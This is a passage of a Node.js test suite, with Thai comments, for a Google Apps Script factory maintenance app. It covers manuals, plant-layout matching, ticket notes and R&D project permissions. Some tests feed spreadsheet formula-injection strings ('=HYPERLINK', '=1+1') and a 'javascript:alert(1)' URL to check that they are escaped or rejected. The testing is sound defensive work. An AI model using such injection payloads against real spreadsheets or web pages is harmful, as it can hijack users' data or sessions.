  assert.strictEqual(r.books.length, 1, "เล่มที่ปิดใช้งาน/ไม่มีรหัสต้องไม่ขึ้น");
  assert.strictEqual(r.books[0].fileId, "1AbCdEfGhIjKlMnOpQrStUvWxYz012345", "ดึงรหัสไฟล์จากลิงก์ Drive");
  assert.strictEqual(r.books[0].pages, 170);
  assert.strictEqual(r.links.length, 1, "แถวผูกของเล่มที่ปิด/ไม่มี ต้องถูกตัด");
  Object.assign(gas, SAVE);

  const code = fs.readFileSync("gas/Code.gs", "utf8"), app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
  assert.ok(/function apiManuals\(token\)\s*\{\s*requireAuth_\(token(, undefined, true)?\)/.test(code));
  assert.ok(/NEED_LOGIN = \[[^\]]*"manuals"/.test(app), "หน้าห้องสมุดต้องบังคับล็อกอิน");
  assert.ok(!idx.includes('data-tab="manuals"'), "ห้องสมุดรวมอยู่ใต้เมนูความรู้ช่าง ไม่มีปุ่มเมนูของตัวเอง");
  assert.ok(/needs-login[^>]*data-tab="parts"[^>]*>[\s\S]*?ความรู้ช่าง/.test(idx), "เมนูความรู้ช่างต้องซ่อนจนล็อกอิน");
  assert.ok(idx.split('data-know="manuals"').length === 3 && idx.split('data-know="parts"').length === 3, "แถบสลับต้องอยู่ทั้งสองหน้า");
  assert.ok(/id="tab-manuals"[^>]*>\s*<h2 class="sr-only">/.test(idx) && /id="tab-parts"[^>]*>\s*<h2 class="sr-only">/.test(idx), "สองหน้าต้องมีหัวข้อ");
  assert.ok(/b\.dataset\.tab === \(name === "manuals" \? "parts" : inMach \? "mlog" : name\)/.test(app), "หน้าคู่มือต้องไฮไลต์เมนูความรู้ช่าง");
  assert.ok(/partSheet_\(SHEET_MANUAL/.test(code) && /partSheet_\(SHEET_MANLINK/.test(code), "setup/upgradeSheet ต้องสร้างชีตคู่มือ");

  // ฟังก์ชันแนะนำเป็นฟังก์ชันบริสุทธิ์ — ตัดมาจาก app.html รันตรง ๆ
  const src = app.match(/function manualSuggest\(links, ctx\) \{[\s\S]*?\n\}\n/)[0];
  const sug = vm.runInNewContext("(" + src.replace(/^function manualSuggest/, "function") + ")");
  const S = (a, c) => JSON.parse(JSON.stringify(sug(a, c)));
  const links = [
    { book: "A", page: 10, diagram: "D1", ref: "3", machine: "" },          // ชิ้นส่วนตรง
    { book: "A", page: 11, diagram: "D1", ref: "4", machine: "" },          // ชิ้นส่วนอื่นของแผนภาพเดียวกัน → ห้ามขึ้น
    { book: "B", page: 5, diagram: "D1", ref: "", machine: "" },            // อุปกรณ์ตรง
    { book: "C", page: 7, diagram: "", ref: "", machine: "M1" },            // เครื่องตรง
    { book: "D", page: 2, diagram: "D2", ref: "", machine: "" },            // อุปกรณ์ของเครื่อง
    { book: "E", page: 9, diagram: "D9", ref: "", machine: "" },            // ไม่เกี่ยว
  ];
  let h = S(links, { machine: "M1", partRef: "D1#3 · x", diagIds: ["D1", "D2"] });
  assert.deepStrictEqual(h.map((x) => x.book), ["A", "C", "B", "D"], "เรียงตามความเจาะจง และตัดชิ้นส่วนอื่น/เรื่องไม่เกี่ยว");
  assert.ok(!h.some((x) => x.page === 11), "ชิ้นส่วนอื่นของแผนภาพเดียวกันต้องไม่ขึ้น");
  assert.deepStrictEqual(S(links, {}), [], "ไม่มีบริบท = ไม่แนะนำอะไร");
  assert.strictEqual(S(Array(20).fill(0).map((_, i) => ({ book: "X", page: i + 1, machine: "M1" })), { machine: "M1" }).length, 6, "จำกัด 6 รายการ");
  assert.strictEqual(S([{ book: "X", page: 1, machine: "M1" }, { book: "X", page: 1, diagram: "D1", ref: "" }], { machine: "M1", partRef: "D1" }).length, 1, "เล่ม+หน้าเดียวกันไม่ซ้ำ");
}

// ═══ ผังโรงงาน: จับคู่ชื่อเครื่องในผังกับทะเบียน (alias) ═══
{
  const pl = fs.readFileSync("gas/plant.html", "utf8"), lay = fs.readFileSync("gas/plant_layout.html", "utf8");
  const norm = pl.match(/const normName = [^\n]*\n/)[0];
  const rec = pl.match(/function reconcile\(machines\) \{[\s\S]*?\n\}\n/)[0];
  const run = (LAYOUT, machines) => {
    const c = { LAYOUT, MACHINES: [], OFFMAP: [] };
    vm.runInNewContext(norm + rec.replace(/^function reconcile/, "var reconcile = function") + ";reconcile(machines);", Object.assign(c, { machines }));
    return c;
  };
  // ชื่อสำรอง: ชื่อในผังต่างจากทะเบียนก็จับคู่ได้ และทะเบียนแถวเดียวไม่แชร์สถานะให้เครื่องในผังสองตัว
  const L = [{ id: "a", n: "Extrusion machine #1 - 80", alias: ["Extrusion 1 - 80"] }, { id: "b", n: "M1", alias: ["Powder mill"] },
             { id: "c", n: "M2", alias: ["Powder mill 2"] }, { id: "d", n: "ไม่มีในทะเบียน" }];
  const M = [{ name: "Extrusion 1 - 80", code: "E1", aliases: ["Ext1-80"] }, { name: "Powder mill", code: "P", aliases: ["Powder mill 1", "Powder mill 2"] }, { name: "ไม่มีในผัง", code: "Z" }];
  const r = run(L, M);
  assert.deepStrictEqual(r.MACHINES.map((m) => m.known), [true, true, false, false], "แถวทะเบียนเดียวจับคู่ได้ตัวเดียว");
  assert.strictEqual(r.MACHINES[0].n, "Extrusion 1 - 80", "ชื่อที่แสดงมาจากทะเบียน");
  assert.deepStrictEqual(JSON.parse(JSON.stringify(r.OFFMAP)), ["ไม่มีในผัง"]);
  // ของจริง: เครื่องที่วางอยู่แล้วในผังต้องจับคู่ทะเบียนตั้งต้นได้ (เดิมหลุด 11 ตัวเพราะสะกดต่างกัน)
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  const seg = code.slice(code.indexOf("ensure_(SHEET_MACHINES,"), code.indexOf("ensure_(SHEET_PMPLAN"));
  const reg = [...seg.matchAll(/\[\s*'([^']*)',\s*'([^']*)',\s*'([^']*)',\s*'([^']*)',\s*'([^']*)',\s*'([^']*)',\s*'([^']*)',\s*'([^']*)',\s*'([^']*)'\s*\]/g)]
    .filter((m) => m[9] === "ใช่").map((m) => ({ name: m[2], code: m[1], aliases: m[8].split(",").map((s) => s.trim()).filter(Boolean) }));
  const ctx = {}; vm.runInNewContext(lay.replace(/<\/?script[^>]*>/g, "") + ";this.LAYOUT = LAYOUT;", ctx);
  const real = run(ctx.LAYOUT, reg), known = (id) => real.MACHINES.find((m) => m.id === id).known;
  assert.ok(!/NaN|undefined/.test(JSON.stringify(real.MACHINES.map((m) => m.n))));
  /* ส่วนนี้เจาะจงผังของโรงงานต้นทาง — รีโป template มีผังตัวอย่างกลาง ๆ ข้ามไป */
  if (ctx.LAYOUT.some((m) => m.id === "ext1")) {
    ["ext1", "ext2", "ext3", "uv1", "uv2", "air2", "air3", "mil1", "cool1", "cool2", "mix2", "mix3", "cut1", "xpe1"].forEach((id) => assert.ok(known(id), id + " ต้องจับคู่ทะเบียนได้"));
  }
}

// ═══ ผังโรงงาน: state model (ฟังก์ชันบริสุทธิ์ แยกจากการวาด) ═══
{
  const pl = fs.readFileSync("gas/plant.html", "utf8");
  const src = pl.match(/function plantModel\(state, machines, stages\) \{[\s\S]*?\n\}\n/)[0];
  const model = vm.runInNewContext("(" + src.replace(/^function plantModel/, "function") + ")");
  const J = (o) => JSON.parse(JSON.stringify(o));                                  // ข้ามขอบ vm
  const ms = ["a1", "a2", "b1", "c1"].map((id) => ({ id }));
  const ST = [{ id: "A", ids: ["a1", "a2"] }, { id: "B", ids: ["b1"] }, { id: "C", ids: ["c1"] }];
  const run = (s) => J(model(s, ms, ST));

  let r = run({ a1: "run", a2: "run", b1: "run", c1: "run" });
  assert.ok(Object.values(r.moving).every(Boolean), "เดินทั้งหมด = เคลื่อนไหวทั้งหมด");
  assert.deepStrictEqual(r.stages.map((x) => x.level), ["full", "full", "full"]);
  assert.deepStrictEqual(r.flows.map((f) => f.state), ["active", "active"]);
  assert.ok(r.flows.every((f) => !f.starved));

  r = run({ a1: "run", a2: "stop", b1: "run", c1: "run" });
  assert.strictEqual(r.stages[0].level, "part", "เดินบางตัว");
  assert.deepStrictEqual([r.moving.a1, r.moving.a2], [true, false], "ตัวที่หยุดต้องไม่เคลื่อนไหว");
  assert.strictEqual(r.flows[0].state, "active", "ยังมีเครื่องเดินอยู่ เส้นยังไหล");

  r = run({ a1: "stop", a2: "stop", b1: "run", c1: "run" });
  assert.strictEqual(r.flows[0].state, "blocked", "ต้นทางเสียทั้งขั้น = เส้นติด");
  assert.strictEqual(r.flows[0].starved, true, "ปลายทางเดินอยู่แต่ไม่มีของส่งมา");
  assert.strictEqual(r.flows[1].state, "active");

  r = run({ a1: "plan", a2: "plan", b1: "run", c1: "unknown" });
  assert.strictEqual(r.flows[0].state, "idle", "หยุดตามแผนไม่ใช่ติดขัด");
  assert.strictEqual(r.flows[1].state, "active");
  assert.strictEqual(r.moving.c1, false, "ไม่ทราบสถานะต้องไม่ถูกเดาว่าเดิน");

  r = run({});                                                                      // ยังไม่มีข้อมูลสถานะเลย
  assert.ok(Object.values(r.moving).every((v) => v === false));
  assert.deepStrictEqual(r.flows.map((f) => f.state), ["idle", "idle"]);
  assert.deepStrictEqual(r.stages.map((x) => x.unknown), [0, 0, 0], "ไม่มีค่า = ไม่นับว่า unknown (ผู้เรียกกำหนดเป็น unknown เอง)");
  assert.ok(/data-move/.test(pl) && !/stageRun/.test(pl), "ตัววาดต้องอ่านจากโมเดล ไม่มีกฎซ้ำ");
}

// ═══ บันทึกคุยกันในใบงาน ═══
{
  const SAVE = { requireAuth_: gas.requireAuth_, rowsToObjects_: gas.rowsToObjects_, partsRead_: gas.partsRead_, sheet_: gas.sheet_,
                 verify_: gas.verify_, partSheet_: gas.partSheet_, CacheService: gas.CacheService, LockService: gas.LockService, SpreadsheetApp: gas.SpreadsheetApp };
  const rows = [];                                                                  // แถวในชีต "บันทึกในใบงาน" (หลังหัวตาราง)
  let user = { name: "ช่างชล", email: "c@x" }, cacheCleared = 0;
  gas.requireAuth_ = (t) => { if (!t) throw new Error("ต้องเข้าสู่ระบบก่อน"); return user; };
  gas.rowsToObjects_ = () => [{ ticket_id: "MT-1/2569", status: "รอซ่อม" }, { ticket_id: "MT-2/2569", status: "รอซ่อม" }];
  gas.partsRead_ = (n) => (n === gas.SHEET_TNOTE ? rows.map((r) => ({ "เวลา": r[0], "เลขใบ": r[1], "ผู้บันทึก": r[2], "ข้อความ": r[3] })) : []);
  gas.sheet_ = (n) => { assert.strictEqual(n, gas.SHEET_TNOTE); return { appendRow: (r) => rows.push(r) }; };
  let made = 0; gas.partSheet_ = (n, h) => { assert.strictEqual(n, gas.SHEET_TNOTE); assert.deepStrictEqual(JSON.parse(JSON.stringify(h)), JSON.parse(JSON.stringify(gas.TNOTE_HEAD))); made++; return ""; };
  gas.LockService = { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) };
  gas.SpreadsheetApp = { flush() {} };
  gas.CacheService = { getScriptCache: () => ({ get: () => null, put() {}, remove: () => { cacheCleared++; } }) };

  assert.throws(() => gas.apiAddTicketNote("", "MT-1/2569", "x"), /เข้าสู่ระบบ/, "ต้องล็อกอินก่อนเขียน");
  assert.throws(() => gas.apiTicketNotes("", "MT-1/2569"), /เข้าสู่ระบบ/, "ต้องล็อกอินก่อนอ่าน");
  assert.throws(() => gas.apiAddTicketNote("t", "MT-1/2569", "   \n "), /ยังไม่ได้พิมพ์/, "ข้อความว่าง");
  assert.throws(() => gas.apiAddTicketNote("t", "MT-1/2569", "ก".repeat(501)), /ยาวเกิน/, "ยาวเกินเพดาน");
  assert.throws(() => gas.apiAddTicketNote("t", "MT-999/2569", "สวัสดี"), /ไม่พบใบ/, "เลขใบที่ไม่มีจริงต้องไม่ถูกเก็บ");
  assert.strictEqual(rows.length, 0, "ที่ถูกปฏิเสธต้องไม่เขียนอะไรลงชีต");

  const r1 = gas.apiAddTicketNote("t", "MT-1/2569", "  อะไหล่มา\nแล้ว  ");
  assert.strictEqual(r1.text, "อะไหล่มา แล้ว", "ย่อช่องว่าง/ขึ้นบรรทัดเป็นช่องว่างเดียว ตัดหัวท้าย");
  assert.strictEqual(r1.by, "ช่างชล", "ผู้บันทึกมาจากบัญชีที่ล็อกอิน");
  assert.strictEqual(rows[0].length, 4); assert.strictEqual(rows[0][1], "MT-1/2569"); assert.ok(/^\d{4}-\d\d-\d\dT/.test(rows[0][0]), "เวลาเป็น ISO");
  assert.strictEqual(cacheCleared, 1, "เพิ่มข้อความแล้วต้องล้างแคชดัชนี");
  assert.strictEqual(made, 1, "ชีตถูกสร้างตอนข้อความแรกถ้ายังไม่มี");
  user = { name: "=HYPERLINK(\"x\")", email: "e@x" };
  gas.apiAddTicketNote("t", "MT-1/2569", "=1+1");
  assert.ok(/^'=/.test(rows[1][2]) && /^'=/.test(rows[1][3]), "ขึ้นต้นด้วย = ต้องไม่กลายเป็นสูตร");
  user = { name: "หัวหน้าเอก", email: "l@x" };
  gas.apiAddTicketNote("t", "MT-2/2569", "ใบอื่น");

  const list = gas.apiTicketNotes("t", "MT-1/2569");
  assert.strictEqual(list.length, 2, "เห็นเฉพาะข้อความของใบนี้");
  assert.ok(list.every((n) => n.at && n.by && n.text));
  assert.deepStrictEqual(JSON.parse(JSON.stringify(list.map((n) => n.at))), list.map((n) => n.at).slice().sort(), "เรียงเก่า→ใหม่");

  // ดัชนีที่แนบกับรายการใบ: เฉพาะคนล็อกอิน
  const idx = JSON.parse(JSON.stringify(gas.tnoteIndex_()));
  assert.strictEqual(idx["MT-1/2569"].n, 2); assert.strictEqual(idx["MT-2/2569"].by, "หัวหน้าเอก");
  const tk = [{ ticket_id: "MT-1/2569" }, { ticket_id: "MT-2/2569" }, { ticket_id: "MT-3/2569" }];
  gas.withNotes_(tk);
  assert.deepStrictEqual([tk[0].note_n, tk[1].note_n, tk[2].note_n], [2, 1, undefined], "ใบที่ไม่มีข้อความไม่ได้ฟิลด์");
  gas.verify_ = () => false;                                                        // ไม่ได้ล็อกอิน = มุมมอง public
  gas.rowsToObjects_ = () => [{ ticket_id: "MT-1/2569", machine_name: "UV 1", status: "รอซ่อม", note_n: 9 }];
  const pub = gas.apiGetTickets("", {});
  assert.ok(!("note_n" in pub.tickets[0]) && pub.scope === "public", "คนไม่ล็อกอินต้องไม่เห็นแม้แต่จำนวนข้อความ");
  gas.verify_ = () => true;
  const fullView = gas.apiGetTickets("t", {});
  assert.strictEqual(fullView.tickets[0].note_n, 2, "คนล็อกอินเห็นจำนวนข้อความ");

  // ชีตข้อความพังต้องไม่ทำให้รายการใบทั้งหน้าพัง
  gas.partsRead_ = () => { throw new Error("sheet broken"); };
  assert.deepStrictEqual(JSON.parse(JSON.stringify(gas.tnoteIndex_())), {}, "อ่านชีตข้อความไม่ได้ = ไม่มีข้อความ ไม่ throw");
  Object.assign(gas, SAVE);

  const code = fs.readFileSync("gas/Code.gs", "utf8"), app = fs.readFileSync("gas/app.html", "utf8");
  assert.ok(/partSheet_\(SHEET_TNOTE, TNOTE_HEAD\)/.test(code) && code.split("partSheet_(SHEET_TNOTE").length === 4, "setup, upgradeSheet และตอนเพิ่มข้อความแรกต้องสร้างชีต");
  assert.ok(/function apiTicketNotes\(token, ticketId\)\s*\{\s*requireAuth_\(token(, undefined, true)?\)/.test(code) && /function apiAddTicketNote\(token, ticketId, text\)\s*\{\s*var u = requireAuth_\(token\)/.test(code));
  assert.ok(!/setValue|deleteRow|clearContent/.test(code.slice(code.indexOf("function apiAddTicketNote"), code.indexOf("function apiAddTicketNote") + 1400)), "ไม่มีทางแก้/ลบข้อความ");
  assert.ok(/id="mNotes"/.test(app) && /gsAuth\("apiAddTicketNote"/.test(app) && /key: `note:\$\{t\.ticket_id\}:\$\{t\.note_n\}`/.test(app), "กล่องบันทึก + กระดิ่งเตือน");
}

// ═══ R&D Hub: สิทธิ์ · ตรวจค่า · โปรเจค/งานย่อย/Lab · Log · เตือน ═══
{
  const SAVE = { requireAuth_: gas.requireAuth_, partSheet_: gas.partSheet_, sheet_: gas.sheet_, partsRead_: gas.partsRead_, writeAudit_: gas.writeAudit_,
                 LockService: gas.LockService, SpreadsheetApp: gas.SpreadsheetApp, CacheService: gas.CacheService, rdToday_: gas.rdToday_, usersNow_: gas.usersNow_ };
  const heads = { [gas.SHEET_RDPROJ]: gas.RDPROJ_HEAD, [gas.SHEET_RDTASK]: gas.RDTASK_HEAD, [gas.SHEET_RDLAB]: gas.RDLAB_HEAD, [gas.SHEET_RDLOG]: gas.RDLOG_HEAD };
  const fk = {}, audits = [];
  const fake = (n) => fk[n] || (fk[n] = { rows: [], head: heads[n],
    getLastRow() { return this.rows.length + 1; },
    getRange(r, c, nr, nc) { const me = this; return { setNumberFormat() {}, getValues: () => me.rows.slice(r - 2, r - 2 + nr).map((x) => x.slice()), setValues: (v) => { v.forEach((x, i) => { me.rows[r - 2 + i] = x.slice(); }); } }; },
    appendRow(x) { this.rows.push(x.slice()); } });
  const objs = (n) => (fk[n] ? fk[n].rows.map((r) => Object.fromEntries(fk[n].head.map((h, i) => [h, r[i]]))) : []);
  let user = { name: "คุณวิจัย", email: "r@x", role: "TECH", perms: "RD" };
  const cache = {};
  gas.requireAuth_ = (t) => { if (!t) throw new Error("ต้องเข้าสู่ระบบก่อน"); return Object.assign({}, user); };
  gas.partSheet_ = () => ""; gas.sheet_ = (n) => fake(n); gas.partsRead_ = (n) => objs(n);
  gas.writeAudit_ = (a, id, d, w) => audits.push({ a, id, d: JSON.parse(JSON.stringify(d || [])), w });
  gas.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }; gas.SpreadsheetApp = { flush() {} };
  gas.CacheService = { getScriptCache: () => ({ get: (k) => cache[k] || null, put: (k, v) => { cache[k] = v; }, remove: (k) => { delete cache[k]; } }) };
  gas.rdToday_ = () => "2026-10-19";
  gas.usersNow_ = () => ({ "r@x": { name: "คุณวิจัย", role: "TECH", perms: "RD", active: true }, "b@x": { name: "ผู้บริหาร", role: "ENG", perms: "RDVIEW", active: true }, "t@x": { name: "ช่าง", role: "TECH", perms: "", active: true } });
  const J = (o) => JSON.parse(JSON.stringify(o));

  // สิทธิ์
  const lv = (role, perms) => gas.rdLevel_({ role, perms });
  assert.deepStrictEqual([lv("TECH", ""), lv("ENG", ""), lv("ADMIN", ""), lv("TECH", "RD"), lv("ENG", "rdview"), lv("ENG", "RDVIEW, RD"), lv("TECH", "RDX"), lv("TECH", undefined)],
    ["", "", "edit", "edit", "view", "edit", "", ""], "ตารางสิทธิ์ R&D");
  assert.throws(() => gas.apiRdBoard(""), /เข้าสู่ระบบ/);
  user = { name: "ช่าง", email: "t@x", role: "TECH", perms: "" };
  assert.throws(() => gas.apiRdBoard("t"), /ไม่มีสิทธิ์ใช้งาน R&D/, "ช่างทั่วไปอ่านไม่ได้");
  assert.throws(() => gas.apiRdSaveProject("t", { name: "x", type: "สินค้าใหม่", owner: "a" }), /ไม่มีสิทธิ์/, "ช่างทั่วไปเขียนไม่ได้");
  assert.strictEqual(gas.apiRdAccess("t").level, "");
  user = { name: "ผู้บริหาร", email: "b@x", role: "ENG", perms: "RDVIEW" };
  assert.ok(Array.isArray(gas.apiRdBoard("t").projects), "ผู้บริหารดูได้");
  assert.throws(() => gas.apiRdSaveProject("t", { name: "x", type: "สินค้าใหม่", owner: "a" }), /ดูข้อมูล R&D ได้อย่างเดียว/, "ผู้บริหารเขียนไม่ได้");
  assert.throws(() => gas.apiRdSaveTask("t", {}), /ดูข้อมูล R&D ได้อย่างเดียว/);
  assert.throws(() => gas.apiRdSaveLab("t", {}), /ดูข้อมูล R&D ได้อย่างเดียว/);
  assert.strictEqual(fk[gas.SHEET_RDPROJ], undefined, "ที่ถูกปฏิเสธต้องไม่แตะชีต");

  // ตรวจค่า
  assert.throws(() => gas.rdDate_("2026-02-30", "วัน"), /ปปปป-ดด-วว/);
  assert.throws(() => gas.rdDate_("19/10/2026", "วัน"), /ปปปป/);
  assert.strictEqual(gas.rdDate_("", "วัน"), "");
  assert.strictEqual(gas.rdDate_("2026-10-19", "วัน"), "2026-10-19");
  assert.throws(() => gas.rdEnum_("x", ["a"], "สถานะ"), /ไม่ถูกต้อง/);
  assert.throws(() => gas.rdNum_("abc", 0, 100, "%"), /ตัวเลข/);
  assert.throws(() => gas.rdNum_(101, 0, 100, "%"), /ตัวเลข/);
  assert.throws(() => gas.rdUrl_("http://x.com/a"), /https/);
  assert.throws(() => gas.rdUrl_("javascript:alert(1)"), /https/);
  assert.strictEqual(gas.rdUrl_("https://drive.google.com/x"), "https://drive.google.com/x");
  assert.throws(() => gas.rdText_("  ", 5, "ชื่อ", true), /ต้องระบุ/);
  assert.throws(() => gas.rdText_("ก".repeat(6), 5, "ชื่อ"), /ยาวเกิน/);

  // โปรเจค
  user = { name: "คุณวิจัย", email: "r@x", role: "TECH", perms: "RD" };
  const P1 = J(gas.apiRdSaveProject("t", { name: " สูตรพื้น SPC ใหม่ ", type: "สินค้าใหม่", owner: "คุณวิจัย", start: "2026-10-01", due: "2026-12-31" }));
  assert.strictEqual(P1["รหัสโปรเจค"], "RD-P-26-01");
  assert.strictEqual(P1["ชื่อโปรเจค"], "สูตรพื้น SPC ใหม่");
  assert.strictEqual(P1["สถานะ"], "วางแผน");
  assert.strictEqual(P1["สร้างโดย"], "คุณวิจัย");
  const P2 = J(gas.apiRdSaveProject("t", { name: "ลดต้นทุน CaCO3", type: "ลดต้นทุน", owner: "คุณวิจัย", due: "2026-10-10" }));
  assert.strictEqual(P2["รหัสโปรเจค"], "RD-P-26-02", "เลขรันต่อ");
  assert.throws(() => gas.apiRdSaveProject("t", { name: "x", type: "สินค้าใหม่", owner: "a", start: "2026-05-02", due: "2026-05-01" }), /ไม่ก่อนวันเริ่ม/);
  assert.throws(() => gas.apiRdSaveProject("t", { name: "x", type: "ไม่มีประเภทนี้", owner: "a" }), /ประเภท/);
  assert.throws(() => gas.apiRdSaveProject("t", { id: "RD-P-26-99", name: "x", type: "สินค้าใหม่", owner: "a" }), /ไม่พบรายการ/, "แก้รหัสที่ไม่มีต้องไม่สร้างใหม่เงียบ ๆ");
  assert.strictEqual(fk[gas.SHEET_RDPROJ].rows.length, 2, "ที่ถูกปฏิเสธต้องไม่เขียนชีต");
  const before = audits.length;
  user = { name: "คนอื่นแก้", email: "r@x", role: "TECH", perms: "RD" };
  const P1b = J(gas.apiRdSaveProject("t", { id: "RD-P-26-01", name: "สูตรพื้น SPC ใหม่", type: "สินค้าใหม่", owner: "คุณวิจัย", start: "2026-10-01", due: "2026-12-31", status: "กำลังทำ" }));
  assert.strictEqual(P1b["สร้างโดย"], "คุณวิจัย", "ผู้สร้างเดิมไม่ถูกทับตอนแก้");
  assert.strictEqual(P1b["สถานะ"], "กำลังทำ");
  const au = audits.slice(before);
  assert.strictEqual(au.length, 1);
  assert.strictEqual(au[0].w, "คนอื่นแก้");
  assert.deepStrictEqual(au[0].d.map((x) => x.field), ["สถานะ"], "Audit เก็บเฉพาะช่องที่เปลี่ยน");
  assert.strictEqual(au[0].d[0].oldValue, "วางแผน");
  const nAudit = audits.length;
  gas.apiRdSaveProject("t", { id: "RD-P-26-01", name: "สูตรพื้น SPC ใหม่", type: "สินค้าใหม่", owner: "คุณวิจัย", start: "2026-10-01", due: "2026-12-31", status: "กำลังทำ" });
  assert.strictEqual(audits.length, nAudit, "บันทึกซ้ำโดยไม่เปลี่ยนอะไรต้องไม่ลง Audit");
  user = { name: "คุณวิจัย", email: "r@x", role: "TECH", perms: "RD" };
  gas.apiRdSaveProject("t", { name: "=HYPERLINK(\"x\")", type: "อื่น ๆ", owner: "a" });
  assert.ok(/^'=/.test(fk[gas.SHEET_RDPROJ].rows[2][1]), "ขึ้นต้น = ต้องไม่เป็นสูตรในชีต");

  // งานย่อย
  assert.throws(() => gas.apiRdSaveTask("t", { project: "RD-P-26-77", name: "x" }), /ไม่พบโปรเจค/);
  const T1 = J(gas.apiRdSaveTask("t", { project: "RD-P-26-01", name: "เตรียมวัตถุดิบ", owner: "คุณวิจัย", start: "2026-10-02", due: "2026-10-09", pct: 40, status: "กำลังทำ" }));
  assert.strictEqual(T1["รหัสงาน"], "RD-P-26-01.01");
  const T2 = J(gas.apiRdSaveTask("t", { project: "RD-P-26-01", name: "ผสมและรีดตัวอย่าง", owner: "คุณวิจัย", start: "2026-10-10", due: "2026-10-20", after: "RD-P-26-01.01" }));
  assert.strictEqual(T2["รหัสงาน"], "RD-P-26-01.02");
  assert.strictEqual(T2["ความคืบหน้า (%)"], 0);
  assert.strictEqual(J(gas.apiRdSaveTask("t", { project: "RD-P-26-02", name: "งานของโปรเจค 2" }))["รหัสงาน"], "RD-P-26-02.01", "เลขงานรันแยกตามโปรเจค");
  assert.throws(() => gas.apiRdSaveTask("t", { project: "RD-P-26-02", name: "x", after: "RD-P-26-01.01" }), /ไม่อยู่ในโปรเจคนี้/, "ต้องรองานในโปรเจคอื่นไม่ได้");
  assert.throws(() => gas.apiRdSaveTask("t", { id: "RD-P-26-01.02", project: "RD-P-26-01", name: "x", after: "RD-P-26-01.02" }), /รอตัวเอง/);
  assert.throws(() => gas.apiRdSaveTask("t", { project: "RD-P-26-01", name: "x", pct: 150 }), /ตัวเลข/);
  assert.strictEqual(J(gas.apiRdSaveTask("t", { id: "RD-P-26-01.01", project: "RD-P-26-01", name: "เตรียมวัตถุดิบ", status: "เสร็จ", pct: 40, start: "2026-10-02", due: "2026-10-09" }))["ความคืบหน้า (%)"], 100, "เสร็จ = 100%");
  assert.strictEqual(fk[gas.SHEET_RDTASK].rows[0][1], "RD-P-26-01", "แก้งานแล้วโปรเจคเดิมไม่ถูกย้าย");

  // ส่ง Lab
  assert.throws(() => gas.apiRdSaveLab("t", { tests: "ความแข็ง", lab: "Lab A", status: "ส่งแล้ว" }), /ต้องมีวันที่ส่ง/);
  assert.throws(() => gas.apiRdSaveLab("t", { tests: "x", lab: "L", url: "http://x" }), /https/);
  assert.throws(() => gas.apiRdSaveLab("t", { tests: "x", lab: "L", project: "RD-P-26-55" }), /ไม่พบโปรเจค/);
  assert.throws(() => gas.apiRdSaveLab("t", { tests: "x", lab: "L", redo: "RD-2610-009" }), /ไม่พบตัวอย่างเดิม/);
  const L1 = J(gas.apiRdSaveLab("t", { project: "RD-P-26-01", tests: "ความแข็ง\nการหดตัวเมื่อโดนความร้อน", kind: "ภายนอก", lab: "Lab A", sent: "2026-10-05", due: "2026-10-12", status: "ส่งแล้ว", cost: 3500 }));
  assert.strictEqual(L1["รหัสตัวอย่าง"], "RD-2610-001");
  assert.strictEqual(L1["ผู้บันทึก"], "คุณวิจัย");
  assert.strictEqual(L1["ชนิด"], "ภายนอก");
  const L2 = J(gas.apiRdSaveLab("t", { tests: "ทดสอบภายในโรงงาน", kind: "ภายใน", lab: "Lab โรงงาน", redo: "RD-2610-001" }));
  assert.strictEqual(L2["รหัสตัวอย่าง"], "RD-2610-002");
  assert.strictEqual(L2["รหัสโปรเจค"], "", "ตัวอย่างไม่ผูกโปรเจคได้");
  assert.strictEqual(L2["ส่งซ้ำจาก"], "RD-2610-001");

  // Board / Log / เตือน
  const board = gas.apiRdBoard("t");
  assert.strictEqual(board.level, "edit");
  assert.deepStrictEqual([board.projects.length, board.tasks.length, board.labs.length], [3, 3, 2]);
  assert.deepStrictEqual(J(board.people), ["คุณวิจัย"], "รายชื่อเลือกผู้รับผิดชอบ = คนที่แก้ได้ ไม่รวมคนดูอย่างเดียว");
  const views = (who) => objs(gas.SHEET_RDLOG).filter((r) => r["การกระทำ"] === "เปิดดู" && r["ผู้ใช้"] === who).length;
  gas.apiRdBoard("t"); gas.apiRdBoard("t");
  assert.strictEqual(views("คุณวิจัย"), 1, "เปิดดูซ้ำภายใน 30 นาทีบันทึกครั้งเดียวต่อคน");
  assert.strictEqual(views("ผู้บริหาร"), 1, "ผู้บริหารที่ดูอย่างเดียวก็มี Log ว่าเปิดดู");
  const log = objs(gas.SHEET_RDLOG);
  assert.ok(log.every((r) => r["เวลา"] && r["ผู้ใช้"] && r["การกระทำ"]), "ทุกบรรทัด Log มีเวลา/ผู้ใช้/การกระทำ");
  assert.ok(log.some((r) => r["การกระทำ"] === "เพิ่ม" && r["เป้าหมาย"] === "RD-P-26-01") && log.some((r) => r["การกระทำ"] === "แก้"), "เพิ่มและแก้ลง Log");

  const keys = J(gas.apiRdAlerts("t")).map((a) => a.key).sort();
  assert.deepStrictEqual(keys, ["l:RD-2610-001:2026-10-12", "p:RD-P-26-02:2026-10-10"], "เตือน: โปรเจคเลยกำหนดของเรา + Lab ส่งแล้วที่เลยกำหนดผล (ไม่เตือนงานที่เสร็จ/ยังไม่ถึงกำหนด)");
  user = { name: "คนอื่น", email: "o@x", role: "TECH", perms: "RD" };
  assert.deepStrictEqual(J(gas.apiRdAlerts("t")), [], "ไม่เตือนงานของคนอื่น");

  Object.assign(gas, SAVE);
  const code = fs.readFileSync("gas/Code.gs", "utf8"), blk = code.slice(code.indexOf("var SHEET_RDPROJ"), code.indexOf("/** ค่าที่หน้าเว็บส่งมาเป็นแค่ข้อความ"));
  assert.ok(!/deleteRow|deleteRows|clearContent|\.clear\(|removeSheet|deleteSheet/.test(blk), "R&D ไม่มีทางลบข้อมูล");
  for (const f of ["apiRdAccess", "apiRdBoard", "apiRdAlerts", "apiRdSaveProject", "apiRdSaveTask", "apiRdSaveLab", "apiRdSaveStd", "apiRdSaveExp"]) {
    assert.ok(new RegExp("function " + f + "\\(token[^)]*\\)\\s*\\{\\s*(var u = |return rdSave\\w+_\\()?(requireRd_|requireAuth_)\\(token").test(blk), f + " ต้องตรวจสิทธิ์เป็นบรรทัดแรก");
  }
